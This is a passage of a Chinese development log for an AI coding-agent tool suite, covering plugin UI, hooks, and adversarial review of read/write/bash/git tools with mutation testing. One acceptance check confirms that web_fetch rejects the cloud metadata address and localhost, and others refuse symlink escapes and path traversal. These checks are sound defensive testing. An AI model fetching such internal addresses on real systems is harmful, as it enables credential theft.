- **交互复核 P1 回修**：重复 key 检查从「全局 callbacks」改成「同一棵树内唯一」——稳定 key 在
  onPress 里重画面板恢复正常（回调允许覆盖）；`记坏` 同原因重复不涨 revision；事件 id ≤256；
  Web 交互请求失败有 warn。复核确认参数内联后 setter/getter 探针 0-1ms 返回、HTTP 200。
- **交互复核 P2 收口**：band/pane 共用 key 命名空间（跨树同 key 报坏）；去掉 onPress 时清掉旧回调
  （重渲染成静态按钮后，客户端不能再触发上一帧闭包）。
- **交互复核最后两个 P2 收口**：band+pane 先校验后原子应用（跨树同 key 报错不再半更新 band）；
  回调改成 staging，**校验通过才合并**（失败帧不会污染上一帧按钮），去掉 onPress 会显式删除；
  **已知边界**：按钮整个从树里移除时旧回调暂保留（按帧 key 剪枝会误删「只更新 band、未重画面板」的回调，
  要做对得给回调表加 surface 归属，下一刀再处理）。
- **TUI 面板第一刀（AC-10，2026-11-30）**：`ModManager` 增 `面板树s`（同版本同引用）；CLI 订阅它在
  状态带之前画第一块面板（封顶 6 行），并计入消息区高度。只读显示；焦点/Enter 交互是下一刀。
- **TUI 面板交互（AC-11，2026-11-30）**：`Ctrl+P` 进/出焦点，↑↓ 在按钮间循环选择，`Enter` 进程内调
  `manager.事件('press')`（不走 HTTP），`Esc` 退出；焦点时其余可打印键吞掉。行渲染抽成 `mod-pane.ts`
  纯函数（Button 行带 key）。
- **桌面面板改落右栏（2026-11-30，用户指出）**：wave/CC 的桌面形态是「面板进右侧栏、输入框上方只放状态带」。
  已把 `panes` 从 `ModBand` 拆到 `ModPaneView`，Dock 新增「面板」页签并在有面板时自动打开；状态带仍在上方。
  两处共用 `useModsFrame`，交互后广播 `daluo:mods-changed` 让两边重拉。
- **TUI 交互复核 P1 已修**：焦点块只吞可打印键（Ctrl+C/D/F/O/U 继续走壳级处理）；
  `press` 返回结果，TUI 在面板上显示 `⚠ 错误原话`（不再 void 丢弃）；多行 Button 只在首行带 key、
  Box row 里的按钮保留 key、Progress 恢复字符条；无按钮时自动退出焦点。
- **生命周期钩子第一刀（AC-12，2026-11-30）**：`on(name, handler)` 真正注册（每 mod 32 条上限），
  manager.钩子 逐 handler 隔离派发、5 秒预算；TUI 会话起来时派发 `session.start`（payload session/cwd）。
  `tool.call` 拦截/改写与 `prompt.*` 留到下一刀。
- **钩子复核 P1 已修**：每条 handler 独立一次 `runInContext` / 独立 5 秒预算（死循环只失败它自己，
  前后 handler 的结果/树保留；超时帧的树被清掉）；TUI 的 `session.start` 挪到首帧之后（setTimeout 0），
  不再阻塞启动；32 条上限按**每 mod** 计；hooks 用 `Object.create(null)`；循环 payload 返回错误；
  注册期日志用 splice 交付一次；只有真报了树才提交回调（不提交「没进树的 Button」）。
- **server 侧生命周期（AC-12，2026-11-30）**：`/chat` 开跑前派发 `session.start`（每会话一次，
  进程内 Set 去重）/ `turn.start`（每轮一次）；钩子面抛错被兜住，不影响这一轮。判据 2 条。
- **钩子复核第二批已修**：TUI `setTimeout` 回调包 try（不再 unhandled 崩进程）；manager 对 `实例.事件`
  再包一层；server 去重键含 root、成功后才记、`turn.start` 独立兜错；回调只提交树里真实存在的 key
  （with-tree ghost 不再可触发）；超时帧清日志。
- **Input / Select（AC-13，2026-11-30）**：回调表改为按 key 唯一（三种控件共用命名空间）；
  桌面端 Input Enter 提交、Select 选择回传；事件端点接受 submit/select（值必须是字符串）；
  TUI 暂只展示这两个控件。判据：core 表单 2 条 + web 1 条 + server 端点校验。
- **表单复核已修**：Select 的 useEffect 只依赖 `node.value`（options 新引用不再把用户选择拉回）；
  `Select.value` 必须字符串且 ∈ options；回调/暂存表用无原型对象（`__proto__`/`constructor` key 安全）；
  事件 kind 必须与元素类型匹配（press 不会触发 onSubmit）；server 端点补错配/非法 kind/缺值判据。
- **表单复核第二批**：Select 的同步改成 reconcile（只有当前值不在 options 或 mod 显式改 value 才同步），
  避免「options 变了就重置」；server 端点补 submit 非字符串值 400、press 带 value 放行判据。
- **Svg / Markdown（AC-14，2026-11-30）**：元素表收完整；Svg 限 source 131072/尺寸 4096/alt 必填，
  桌面走 data URL img（img 上下文不执行脚本），终端回退 `[图：alt]`；Markdown 一期纯文本（不解析语法）。
- **媒体复核已修**：Svg.source / Markdown.text 拒绝孤立 UTF-16 代理（否则 `encodeURIComponent` 抛错打崩 web）；
  web 渲染再加一层 try/catch 退回 alt 文本；Svg 拒空 source、alt 非空白且 ≤100k；构造器不再 `String()` 强转；
  web 状态带与 TUI 一样 2 行封顶（⚠ 优先），面板限高滚动；TUI 面板跳过空行。
- **媒体复核第二批**：web 状态带每条裁成 1 行（多行 Markdown 不再把带撑高）；TUI 对 Code/Markdown 只裁首尾空行、
  保留内部空行（与 web `pre-wrap` 一致）；Svg.source 纯空白拒绝、alt 拆成「缺 / 不是字符串 / 含孤立代理」。
- **TUI 表单编辑（AC-15，2026-11-30）**：`Ctrl+P` 后 Input 可键入（Backspace 退格）、Enter 提交；
  Select 用 ←/→ 循环选项、Enter 回传；本地草稿覆盖显示值但不写回树（下一次以 mod 的树为准）。
- **TUI 表单复核 P1 已修**：草稿在 mod 树更新 / Esc / 焦点退出时清空，非焦点渲染用树值；
  草稿表与 `值s` 默认用无原型对象（`constructor`/`__proto__` key 安全）；Select 提交前校验值仍在 options；
  Delete 不再当 Backspace、Ctrl+Enter 不提交。
- **`tool.call` 观察 + deny（AC-16，2026-11-30）**：`MODS_SERVICE` 挂到 decision ctx（CLI/server 各自 provide）；
  tool-dispatch 在策略之后、执行之前派发 `tool.call`；只允许 `deny`，不改 input、不替策略放行；钩子抛错不影响工具。
  判据：core 3 条。
- **移除控件剪枝（2026-11-30）**：manager 在每次事件/钩子后按当前 band+pane 的 key 并集剪掉回调/类型表；
  整个控件移除后旧 key 立即失效，只更新一侧不会误删另一侧。判据 2 条（移除失效 / band-only 保留）。
- **总验收审计（2026-11-30）**：审查者结论「可完成」，能力面齐全、无代码 P0/P1；唯一 P1 是
  `spec/mods.md` 的范围/不做/边界仍写着旧「不做/下一步」，已整体同步到现状（渲染/交互/钩子/revision/TUI e2e）。
- **兼容层缺口矩阵（2026-12-01，按 code-modernization 实测）**：
  | 能力 | 现状 | 备注 |
  |---|---|---|
  | `$.ui.status/close/invalidate/log` | ✅ 893c5064（AC-17） | 英文+中文别名 |
  | `$.ui.toast` | ✅ 本刀（AC-18） | TTL 200ms..10s |
  | `$.ui.open` | ✅ 本刀（AC-22） | 桌面切页签；TUI 聚焦待接 |
  | `$.ui.blit` / Raster | ✅ 本刀（AC-23） | 终端矩阵，桌面 `<pre>` 回退 |
  | `$.store` | ✅ 0a4abccc（AC-19） | 每 mod 一个 JSON + 限额/原子写 |
  | 插件包 manifest | ✅ 本刀（AC-21） | 解析 CC/大罗形状；loader 切换待下刀 |
  | mods 插件化 | ✅ 本刀（AC-20） | `applyMods` 提供 ctx.mods；CLI/server 不再手工创建 |
  | `$.fs` | ✅ 本刀（AC-24） | 工作区相对路径 + 262KB/200 项限额 |
  | `$.clock.now` | ✅ 本刀（AC-26） | 毫秒时间戳 |
  | `$.clock.after` | ✅ 本刀（AC-27） | 一次性，8 个上限 |
  | `$.clock.every` | ✅ 本刀（AC-28） | 与 after 合计 8 个 |
  | `$.noun.event` | ✅ 本刀（AC-29） | 同 mod 内同步派发；跨 mod 广播未做 |
  | `$.command.register` / `command.run` | ✅ 本刀（AC-30 / AC-32） | 声明 + 执行：TUI `/mods`、桌面 `kind=command` |
  | `turn.complete` | ✅ 本刀（AC-25） | 每轮成功/失败各一次 |
  | `prompt.submit` | ✅ 本刀（AC-31） | 只观察 |
  | `$.prompt.fill` / `$.turn.abort` | ❌ | 会话操作面 |
  | CC 插件目录（plugin.json / hooks.json modules） | ✅ 本刀（AC-21） | loader 已切到 `<configHome>/plugins` |
  | CC `commands/*.md` | ❌ | 只登记路径，未加载到命令面 |
  | `Raster` / `$.ui.blit` | ✅ 本刀（AC-23） | 终端矩阵，桌面 `<pre>` 回退 |
- **toast 复核 P1 已修**：桌面端按 `/mods.toastExpiresAt` 最近过期时间主动重拉（此前只在交互后消失）；
  NaN TTL 落默认 3s；换行压单行；超长截 500；两端统一只展示 1 条。store 定时器仍未在 manager 关闭时统一清（P2）。
- **插件包加载（2026-12-01）**：loader 破坏性切到 `<configHome>/plugins`；root 自身可作一个包，或扫子包；
  包内 `mods`/`hooks modules` 优先，否则发现根级源码文件；CLI/server 传 plugins 根；core/cli/server 夹具已迁移。
- **P2 未修（如实记）**：`check:spec-scenarios` 的行正则对注释里的 `[AC-n]` 仍会放过（本轮未被利用）；
  `class register` / `bound register` 的函数名启发式仍误判（罕见边界）；
  esbuild 仍是 core 的安装依赖（只从策展闭包剥离，安装清单没变小）；`3cf13817` 中间树曾短暂红（改名已暂存、
  import 在下一笔才改），只影响 bisect 可追溯性。

### `U-31` 遗留清空 + `fsync` 开关 ✅（2026-11-27）

用户说「从 1-3，加开关」：把 `U-30` 记的 4 条遗留全做掉、`fsync` 做成旋钮、并处理那个负载型偶发。

| # | 遗留 | 修法 |
|---|---|---|
| ① | `monitor` 没走共享解析器 | 接 `解析路径` + 补 **`pathScoped`**（它此前**连路径门都不走**）+ `cwdScoped` |
| ② | `repo_graph` 索引根相对，切工作目录后分叉 | `cwdScoped` + 相对路径先按会话工作目录解析、再剥索引根；描述点明两种基准 |
| ③ | `subagent_stop` 不认 `subagent:` 前缀、失败报 success | 剥前缀（同 `task_stop` 认 `bash:`）+ 没停到改 `error` 并区分「不存在」/「已非运行中」 |
| ④ | `worktree` 教模型用 `bash cwd`（policy 会强制覆盖） | 改成只教 `working_directory`，明说 bash 的 cwd 会被覆盖 |

**`DALUO_FSYNC` 开关**（已登记进注册表 + 生成物，`check:config` 通过）：`1`/`true`/`on` 开，
走「写 → `fsync` → 关 → `rename`」——**`fsync` 必须在 `rename` 之前**。默认关（高频操作，每次写都付磁盘同步）。

**顺带挖出的第 5、6 条**：

**⑤ 孤儿账本清账不是原子写** —— 这就是**今天三次提交被拦里两次的直接成因**：收尸器用 `writeFile`
（就地截断再写），并发读到「文件是空的」那几毫秒；进程若恰在那刻崩，**整本账都没了**。
改同目录 tmp + `rename`。而测试的轮询条件也错（「死 pid 不在」被空文件满足 ⇒ 提前 break），
改成「账本非空 **且** 死 pid 不在」，并给清理加 `rm` 的 `maxRetries`。

**⑥ 真机验收闸的 `--fault` 依赖 git 状态** —— 它靠「清空台账 + `v<上个标签>..HEAD` 的变更文件」造违规，
**刚发版的瞬间那个范围是空的** ⇒ 闸拿到 `exit 0`，`check:gates` 报 `red-missing`。改成注入**合成的必做面文件**。

**判据**：`[AC-52]` fsync（3 条）· `[AC-53]` `subagent_stop`（3 条）· `[AC-54]` 清账原子性（1 条）。
**变异 5/5 全红**，其中 **3 处第一版不红**（判据不够严，已逐个补强）：不接 fsync（只验内容验不出来）·
不剥前缀（`toContain` 对带前缀的字符串也成立）· 清账回就地写（测试轮询已容忍瞬时空档）。

**顺带**：新增的模块级可变状态（`fsync探针`）与两个新写点都被 `in-process-state` / `side-channel`
两个结构门当场拦下 ⇒ 已按规矩登记。


**第二轮对抗审查（用户问「做过对抗性测试吗」后补跑的）推翻了第一轮的结论**：

审查者复现到「**删 sync 绿、挪序绿、回退 monitor 绿、回退 repo_graph 绿、回退清账 2/8 绿**」——
我第一轮那 5 个变异**全是我自己觉得「这里会错」的地方**，而它选的是「最自然的改坏方式」。
补强后 **8/8 全红**，并修掉 3 条 P1：`repo_graph` 相对路径基准**回归**（无条件 join）·
`fsync` 的 `chmod` 顺序与目录项 `sync` 缺失·判据强度（见 `spec/tools.md` 的对照表）。

**教训**：变异要选「**别人会怎么改坏它**」，不是「我会怎么改坏它」。

### `U-30` 其余 14 工具的跨工具契约 ✅（2026-11-27）

对剩余的 14 个工具做与四核心同样的「**工具 A 的输出能不能原样喂给工具 B**」核查
（`glob` 路径 → `read`/`edit`、`grep` 的 `lineNumber` → `read.offset`、
`session_search` 的 `#seq` → `session_read`、`worktree` → `bash cwd`、`git_commit.paths` → 归属…）。

**通的**：`grep` 行号 → `read` offset（同一语义）· `session_search#seq` → `session_read` ·
`repo_graph` → `read`（工作目录未切时）· `task_list` → `task_stop`/`task_wait`。

**断的两条 P0，根因都不是「某工具算错」，而是「基准各说各的」**：

| P0 | 现场 |
|---|---|
| `glob` 的输出基准随 `path` 形态而变 | `path` 给绝对目录 ⇒ 返回 `sub/x.ts`（相对 searchPath），`read` 按 cwd 解 ⇒ `ENOENT`；而 `path` 给相对目录时碰巧能用 —— **同一个工具两种基准** |
| `git_commit` 的归属基准 | 它**没声明 `cwdScoped`**（拿不到会话工作目录）⇒ 退回 `config.cwd`（仓库根）⇒ 会话改 `ws/x.ts`、提交 `paths:['x.ts']` 时：**会话的劳动成果没被提交**，用户看到「没有可提交的改动」；根下同名文件若被别人改过就被**静默提交错的那一份** |

**修法**：新增 `agent-path.ts` 共享解析器（`会话工作目录` / `解析路径`），
`read`/`edit`/`write`/`multiedit`/`git_commit` 全部声明 **`cwdScoped: true`** 并走它
——**这是它们此前根本没有的「会话工作目录」概念**；`grep`/`glob` 的搜索根与输出统一到同一基点
（落在基点外返回绝对路径）；`glob` 把**解析后的绝对 `searchPath`** 传给 rg。

**附带修掉**：`write` 的「读编码→编码→原子写」整段挪进串行锁（否则并发下终态不等于最后提交的那份，
`atomic-write.test.ts` 当场抓到第 9 版 vs 第 11 版）；`check:verify-tools` 判 `ps` 残留改成**轮询**
（`check:gates` 并发 25 闸时固定 1.6 秒不够，正控会拿到 exit 1 —— **固定睡眠是拿常数赌机器**）。

**判据**：`[AC-50]` 2 条 + `[AC-51]` 2 条（含**结构门**：声明了 `cwdScoped`）。**变异 4/4 全红**。
`[AC-51]` 的结构门是必须的：第一版只写行为判据，而写它时我手动传了 `cwd` ——
**即使源码里那个标志根本没加上，测试也全绿**。又一例「判据看着严、其实没钉住」。

**未修（如实记，下一轮）**：`monitor` 未走共享解析器 · `repo_graph` 索引根相对（切工作目录后分叉，
至少该声明基准）· `subagent_stop` 不认 `subagent:` 前缀且失败报 success · `worktree` 描述与 policy 强制覆盖矛盾。

### `U-29` 四核心工具全量回归型对抗 ✅（2026-11-27）

用户要求「对 read / write / edit / bash 跑一轮**全量回归型**对抗」。两件事分开说：

**① 回归：27 条已修缺陷没有一条退步**（审查者逐条真机复核，129 tests 全绿）——
这点值得留着：它证明多轮修复之间**没有互相踩**。

**② 新面：跨工具契约 5 条冲突 + 1 条描述自相矛盾**。前六轮都是**单工具内部**的缺陷，
这一轮第一次验「**工具之间**对同一份文件的共识」，于是挖到单工具视角看不见的东西。
共同形态：**模型照着工具 A 看到的内容、原样喂给工具 B，磁盘就变了。**

| 级别 | 冲突 | 现场 |
|---|---|---|
| **P0** | `read` 认编码 / `edit` 保编码 / **`write` 没有编码概念** | GBK 的 HTML 读成正确中文 → 原样写回 ⇒ 磁盘变 UTF-8、`<meta>` 还说 gbk ⇒ **自相矛盾文件**，再读 `涓枃` |
| P1 | `read(分段)` 给 LF 归一化正文，`edit` 照抄 ⇒ `splice` 用 LF 拼 | CRLF 文件变**混合行尾** `"a\r\nBETA\nz\r\n"`（`.bat`/Windows 源码真实破坏） |
| P1 | `bash cat` 用 `stdout.trim()` | 吃掉**前导空白** ⇒ `"  lead\nmid\n\n"` → `"lead\nmid"`，模型照抄 `old_string` 失配 |
| P2 | `write` 能写 NUL，`read` 读不回来 | 往返不可逆 |
| P2 | 空文件整读返回哨兵串、分段读返回 `""` | **未修**（改哨兵会动既有口径），如实记为已知边界 |

**修法**：`write` 与 `edit` 同款（原编码 + 原 BOM；认不出 ⇒ fail loud 一字节不动）·
`edit` 先判**主导行尾**并把替换内容（含内层换行）统一转成它 · `bash` 只剥尾部换行不剥前导空白 ·
`write` 拦 NUL · `read` 描述改成把两种读法的差异摆在明面（原来「逐字节切片」与
「行尾归一化为 `\n`」两句互斥）。

**判据**：`[AC-48]` 5 条 + `[AC-49]` 1 条。**变异 6/6 全红**，
其中「edit 精确路不规整行尾」第一版**不红**（形态 B 靠「补尾换行」就过了）⇒
补了「`new_string` 内含多行 LF」那条才红 —— 又一个「判据看着严、其实没钉住」。

**方法教训（已写进 spec）**：**单工具审查看不见跨工具契约**。前六轮审的是「这个工具的各种形态」，
这一轮是「两个工具对同一份文件的共识」—— **另一个维度**，不会因为单工具审得再细而暴露。
所以 `spec/adversarial-review.md` 的提问模板已加「跨工具契约」一类：改任何写读工具都要问
「其它工具看到的还是同一份吗」。

### `U-28` 对抗审查台账闸 ✅（2026-11-27）

用户说「**既然会忘，那就加到 hook 里面**」。这条**一小时内真实失灵两次**，不是假想：
`U-26` 的 6 条修复我只做了自己的探针 + 变异没请 Claude Code（用户问才发现），
补跑后（`U-27`）第一轮结论是「仍需修改」，**第一条是我自己引入的回归**。

**做法：进 `check` 链就等于进 hook** —— `.husky/pre-commit` 只做一件事（`npm run check`），
所以不必另写 hook（少一个能忘记的开关）。

| 件 | 内容 |
|---|---|
| 闸 | `scripts/check-adversarial-log.ts`（`npm run check:adversarial-log`） |
| 台账 | `spec/adversarial-log.json` —— 14 条，含 1 条**基线**（别的会话的债，如实挂着） |
| 提示器 | `npm run adversarial:prompt` —— 把「哪些必做面文件没被覆盖」+ **生成好的提问与 `claude -p` 命令**打出来 |
| spec | `spec/adversarial-review.md`（用户故事 + AC-1..AC-4，登记进场景闸） |

**判据**：必做面只有「改错代价 > 审查成本」的那几处（工具核心 / 事件契约 / 调度器 / runner / policy / 沙箱），
文档·spec·测试·闸脚本·皮肤**不在面内**（否则每次改文档都要审，闸会因为太烦被绕过——那比没有闸更坏）。
范围是**自上个发布标签以来**（发版就是天然边界）。

**防止台账退化成自我安慰表的三个钉子**：
- `rounds` 必须 ≥1（**「审了 0 轮」不是审查**）；`fixed ≤ findings`（修得比发现的多说明数字是编的）；
- `evidence` 必须有（提问文件路径 / 提交哈希 —— **不接受「审过了」**）；
- 闸上线前的债用 `verdict: "baseline"` 挂，**`rounds` 必须为 0**（不许写成审过），且闸每次打印「其中 N 条是基线」。

**判据与变异**：`adversarial-log.test.ts` 15 条（含 `[AC-4]` 真跑子进程验三码分档 0/1/2）；
**变异 6/6 全红**（放宽必做面 · 允许 rounds=0 · 不看 evidence · 不查 fixed>findings · 覆盖判定恒通过 · 空台账不报）。
`check:gates` 真跑 25 个闸通过；`MIN_注册表` 棘轮 **24 → 25**。

**边界如实记**：它挡不住「填假数字」（`rounds:1, findings:0` 编得出来）—— 但至少留下一条可追问的凭据。
基线那 3 个文件（`tool-dispatch` / `scheduler` / `runner` 里别的会话的改动）仍是债，谁动就该升级成真记录。

### `U-27` U-26 那批修复的对抗性复审 ✅（2026-11-27）

用户问「修完，有跑对抗性验证吗」——**没有**。U-26 那 6 条我只做了自己的探针 + 变异，没请敌对视角。
补跑一轮后，**第一轮结论是「仍需修改」**，抓到 3 条 P1，其中**第 1 条是我自己引入的回归**。

| 级别 | 缺陷 | 现场 |
|---|---|---|
| **P1（我的回归）** | `read` 在 cap 边界**丢一个换行** | U-26 为守 cap 选择「不补段末换行」⇒ 照 `nextOffset` 拼回去**少 1 个字符**（原文 100006 / 拼回 100005），正是 `U-24` 修好的逐字节往返。**修一个坏一个** |
| **P1（我在 U-23 引入）** | `worktree remove` **拒绝自己 add 回显的路径** | `add` 回显 realpath（`/private/var/…`），而 `remove` 的边界按 `resolve()` 的 `/var/…` 比 ⇒ 照着回显调 `remove(path=…)` 被自己的工具拒掉（按 branch 却成功） |
| **P1（spec 假话）** | `spec/code-graph.md` 仍写「`max_nodes` 上限没设」 | 代码已设 500。**这与我刚批评 `spec/web-git.md` 是同一条红线** |

**修法**：
- `read`：**收行时就把那一行的段末换行算进预算**（`keptChars + add + 1`）⇒ 成功返回的信封必然「有换行且 ≤ cap」，
  往返成立。**宁可少收一行，也不要整块拒绝**。剩下唯一死角「单行恰好 = cap 且后面还有行」——那一行连自己的换行
  都装不下，按本文件既有纪律（超宽单行不假装截断）**明确报错 + 给出口**。
- `worktree`：合法根也取真身，两种形态都认；界外仍拒。
- 两份 spec 同步（`code-graph.md` 与 `result-budget.md`）。

**判据**：`[AC-46]`（cap 边界往返 3 条）+ `[AC-47]`（worktree 回显路径能喂回 remove 2 条），
另补审查者点名的 **5 处「改坏不红」**：`repo_graph` 边界 500/501 · `session_search` 加 `NaN`/`Infinity` ·
`open_file` 纯空白 · `read` 累计恰好撞 cap · worktree 认真身。**变异 7 处逐个实跑变红**。

**一条判据自身的漏洞也修了**：`[AC-45]` 原来写 `if (typeof out.output === 'string') return` —— 信封一旦不是对象
就**静默变绿**（审查者点名「真空通过」）。现在先断言 `typeof === 'object'`。

### `U-26` 清「已知未修」清单 ✅（2026-11-27）

用户问「还有约 20 条未修，为啥不修」——这个问题问得对，我逐条摊开核对了一遍，结论是**那 20 条不是同类**：

**① 有 1 条是记录过期（代码早修了、spec 没同步）—— 这是假话，必须改**
`spec/web-git.md` 写着「钩子归因靠『存在可执行钩子』，磁盘满会指错」，而 `U-23` 已经把判据收窄成
「stderr 提到钩子，或 stderr 空且存在钩子」+ 支持 `core.hooksPath`。反证已跑：`.git/index.lock` 被占时
消息里不含「钩子」。**spec 与代码分叉就是假话**，已改正并留痕。

**② 有 6 条是便宜的真缺陷 —— 这次全修了（变异 6/6 红）**

| 缺陷 | 现场 |
|---|---|
| `open_file` 非字符串 path **抛 TypeError** | 工具契约是「任何输入都返回 ToolOutcome」，抛异常等于崩溃 |
| `worktree` 的 `add`/`remove` 回显**两个路径形态** | `add` 是 `/private/var/…`、`remove` 是 `/var/…`（同一棵树） |
| `write` 写目录**泄漏内部 tmp 名** | `EISDIR: … rename '/…/adir.3f2a9b1c.tmp'` —— 既报内部名、又没说「你给的是目录」 |
| `session_search` 非法 `limit` **静默回落 20** | `limit: 0` 被当成「没传」⇒ 模型以为只拿 0 条 |
| `repo_graph` 的 `max_nodes` **无上限** | 传 100000 就真往 10 万节点走，一次调用灌满上下文 |
| `read` 截断信封**超自定 cap 一个字符** | cap 是给调用方的预算承诺，能超一次就不是承诺 |

**③ 剩下的是决策或重活，逐条写了「为什么不修」（不是「没时间」）**
- **无 `fsync`**：每次写都付磁盘同步代价，写文件是高频操作 ⇒ 要加得做成可配，**该产品拍板不是我做主**
- **跨进程无锁**：现在保证的是「进程内同路径串行」；跨进程要引文件锁（死锁/陈旧锁/NFS），是另一套机制
- **属主/组/xattr 不保留**：`rename` 只搬内容，`chown`/`setxattr` 跨平台差异大，要先定「保留哪些、保留不了说什么」
- **硬链接被拆链**：与「原子写 = tmp + rename」**直接冲突**（换 inode 必拆链）；要保留只能改成就地写 ⇒ **那比拆链更坏**
- `清老tmp` 扫到用户同形文件：判据已限 `<name>.<8hex>.tmp` + 只清更老的；**误删代价高于残留**，宁保守

### `U-25` 真机验收正式入闸 ✅（2026-11-27）

`U-24` 那轮真机验收原是**临时脚本**（`/tmp/verify/`）—— 它抓出了单测没覆盖的「双前缀」，
却**不随仓库走**，下次谁也不会再跑。所以正式收成闸：`scripts/check-verify-tools.ts`，
`npm run check:verify-tools`，**进 `check` 链**（2.9 秒，跑在 vitest 之前）。

**20 条行为检查**，每条用真文件 / 真会话日志 / 真 git 仓 / 真网络栈，断言可观测结果
（字节数、`ps` 残留、退出码、消息里有没有那句人话）。**不重复**单测的东西：
单测验「给定输入 ⇒ 给定输出」，这里验「给定**真实世界** ⇒ 结果真对」。

**三个防止退化成「永远绿」的设计**：
1. **跑成条数下限**（`MIN_通过 = 15`，依据是源码里可跳过分支 5 条）—— 前置条件塌陷时 `exit 2` 而不是「全通过」；
   **`check-verify-tools.test.ts` 会重算可跳过条数**，以后谁再加可跳过分支而没调下限，测试就红。
2. **`--fault=<id>` 故障注入** —— `gate-registry` 的 G2 靠它证明「这闸真能红」（实测 `exit 1`）。
3. **注册进闸注册表** —— `check:gates` 的 G1 三向穷尽拦住「写了闸却没登记」；`MIN_注册表` 棘轮 **23 → 24**。

**四码分档实测**：正常 `0` / 故障注入 `1` / 根不像本仓 `2` / 跑成数不足 `2`。

**边界如实记**：新克隆上没有 `.daluo/sessions/` 与代码图索引 ⇒ 那 3 条**跳过**（跳过不算通过，输出点名）；
`web_fetch` 两条不联网（SSRF 在解析阶段就拒，走不到真实 I/O）。

### `U-24` 真机验收：拿本仓当靶子逐条复验 ✅（2026-11-27，26 条全过）

单测 + 变异证明「判据能红」，但**不证明产品路径上真的好了**。所以收口后又做了一轮真机验收：
**不造夹具**，直接拿本仓库（真实源文件、真实会话日志、真实 git 仓、真实网络栈）把这次修的每一条逐个复验。

**26 条通过、0 条失败**，关键读数：

| 工具 | 实测证据 |
|---|---|
| `read` | 真源文件 `grep-glob.ts` 原文 43731 / 续读拼回 **43731**（逐字节） |
| `bash` | `grep … 2>&1` 仍判「不是失败」· cwd 不存在说「没能启动」· 超时交接带 `handedOff` · **孙进程 `ps` 残留 0** |
| `web_fetch` | **真网络**拒 `169.254.169.254`（元数据）与 `127.0.0.1` |
| `write` | **umask 022 与 077 下权限都保住 755** · 悬空软链拒绝且链接还在 · 444 只读拒绝且内容不变 |
| `edit` | `$&` 按字面量 · 降级+尾换行不吞行 · GBK 拒绝且**一字节不动** |
| `repo_graph` | 裸/`./`/绝对/尾斜杠**四种形态都查得到** · `stats` 披露 636 条未解析 |
| `git_commit` | 认 husky 钩子（`core.hooksPath`）并点名 · 非钩子原因不归咎钩子 |

外加 `bench:tools` 真机对照（真实 LLM + 真仓）：**daluo 5/5 对，28.7s / 11 次调用**；claudecode 5/5，22.6s / 10 次。

**真机验收又抓出 1 条单测没覆盖的缺陷**：`git add 失败：git add 失败：fatal: …`（双前缀）——
分类器自己拼了前缀、调用点又拼一遍。已修 + 补判据 + 变异变红。

**结论（值得记住的分工）**：变异测试证明**判据与代码同步**；真机验收证明**代码在真实输入下真的对**。
两者都不做，就会出现「判据全绿、产品仍错」——双前缀就是后者：单测里我用的是自己造的消息样本。

### `U-23` 批测补出的 1 条 P0 + 5 条 P1 ✅（2026-11-27）

**这一条推翻了我自己前面写的结论**：`U-21` 里我说「会话面四件套探下来无真缺陷」——
补一轮 Claude Code 敌对视角后，这批连同 `glob`/`repo_graph`/`git_commit`/`task_stop` 一起被挖出 6 条。

| 级别 | 缺陷 | 现场 |
|---|---|---|
| **P0** | `task_stop` **不按会话收窄** | `task_list` 早就只列本会话的，而 `task_stop` 能停**别人**的后台任务；taskId 是顺序号，猜得到 |
| P1 | `session_read` 省 `to_seq` **只读一条**且**不给续读点** | 参数说明写「缺省 = from_seq + 一步分页」，实现是「= from_seq」⇒ 模型照说明省略，拿到 `#1` 没有下一步 |
| P1 | `glob` **兜底不验搜索根** | 没装 rg 时「路径不存在」回 `success []`，rg 路径回 error —— 两条实现路径口径分叉 |
| P1 | `glob` **兜底丢默认排除说明** | 兜底时 `node_modules/**` 回空、一句解释都没有（而兜底遍历硬跳过那两个目录） |
| P1 | `repo_graph` 把「索引里的叶节点」当**磁盘事实** | 磁盘新增依赖方后仍回「是叶节点」且无过期提醒（陈旧检测只哈希答案点到的文件） |
| P1 | `git_commit` 钩子归因**两头都错** | 假阳性：有钩子就把任意失败归咎它；假阴性：husky/`core.hooksPath` 的真钩子失败识别不出 |

**修法**：`task_stop` 加 `provenanceScoped` 按会话收窄 · `session_read` 缺省走一步分页 ·
兜底先 `stat` 根 + 如实说「兜底不进入 node_modules/.git」· `repo_graph` 改成「**索引里**没有」+ 索引时间 + 盲区说明 ·
钩子判据改成「stderr 提到钩子」或「stderr 空且存在可执行钩子」+ 支持 `core.hooksPath`。

**判据**：`[AC-40]`/`[AC-41]` 共 4 条，**变异 6 处实跑变红**。

**方法论教训（比缺陷本身更值钱）**：**自己的探针会沿着自己的假设走**。
我给 `session_read` 写探针时想的是「seq 边界、路径穿越」，于是探了那些、都没问题；
而「**省略可选参数**」这个最普通的用法，一次都没试 —— 参数说明和实现对不上，就这么留着。
**「我探过了没问题」不等于「没有问题」**。

### `U-21` 会话面与界面请求面四件套 ✅（2026-11-27，**无真缺陷**）

`session_read` / `session_search` / `open_file` / `send_file` 是最后一批。真跑探针下来**没有挖到真缺陷**
——这本身是有效结论：缺陷密度取决于「面越宽、越靠近用户，坑越多」，而这四个面窄且守卫齐。

**探过的形态与结果**：

| 工具 | 探的形态 | 结果 |
|---|---|---|
| `open_file`/`send_file` | **软链指到工作区外**（文件与目录两种）、绝对路径越界 | **全拒**——`isWithinDir` 会**解析软链**，不是只比字面路径 |
| `send_file` | 没有界面通道 / 超单文件上限 | 都报错并给替代（「路径写在回复里」「换更小的产物」），不假装已交付 |
| `session_read` | `from_seq` 超末尾 / `to_seq < from_seq` / **路径穿越** | 越界**报出该会话最大 seq**、倒置拒、穿越拒（「只接受文件名」） |
| `session_search` | 空 query / 召回面 | 空 query 拒；**召回面如实回显**（「只扫了最近 N 个 / 共 M 个」） |

**补的是防回归判据，不是修缺陷**：`[AC-39]` 4 条，**变异 3 处实跑变红**。
价值在**钉住一个防得很好的性质**：`isWithinDir` 一旦被「优化」成字符串前缀比较，
界面就会去预览/下载工作区外的文件 —— 而那种改动在正常用例上完全看不出来。

### `U-19` `repo_graph` 对抗性测试 ✅（2026-11-27，2 类）

**工具本体设计是稳的**（记下来免得重查）：陈旧索引**逐条提醒**（点到的文件凡是对不上就点名）·
未解析说明符**如实披露**（`636 条未解析 ⇒ 索引盲区：查不到不等于没有`）· 明说**只索引导出符号**。

**挖到两类，都是「模型最常写的东西工具不认」**：

| 缺陷 | 现场 |
|---|---|
| **路径归一化缺失（P1）** | 模型最常写的四种形态 **全都查不到**：`./packages/…` · 绝对路径 · 尾斜杠 · 重复斜杠 —— 各回一句「索引里没有」⇒ **模型转而逐个读文件**，结构图省一个量级的价值就没了 |
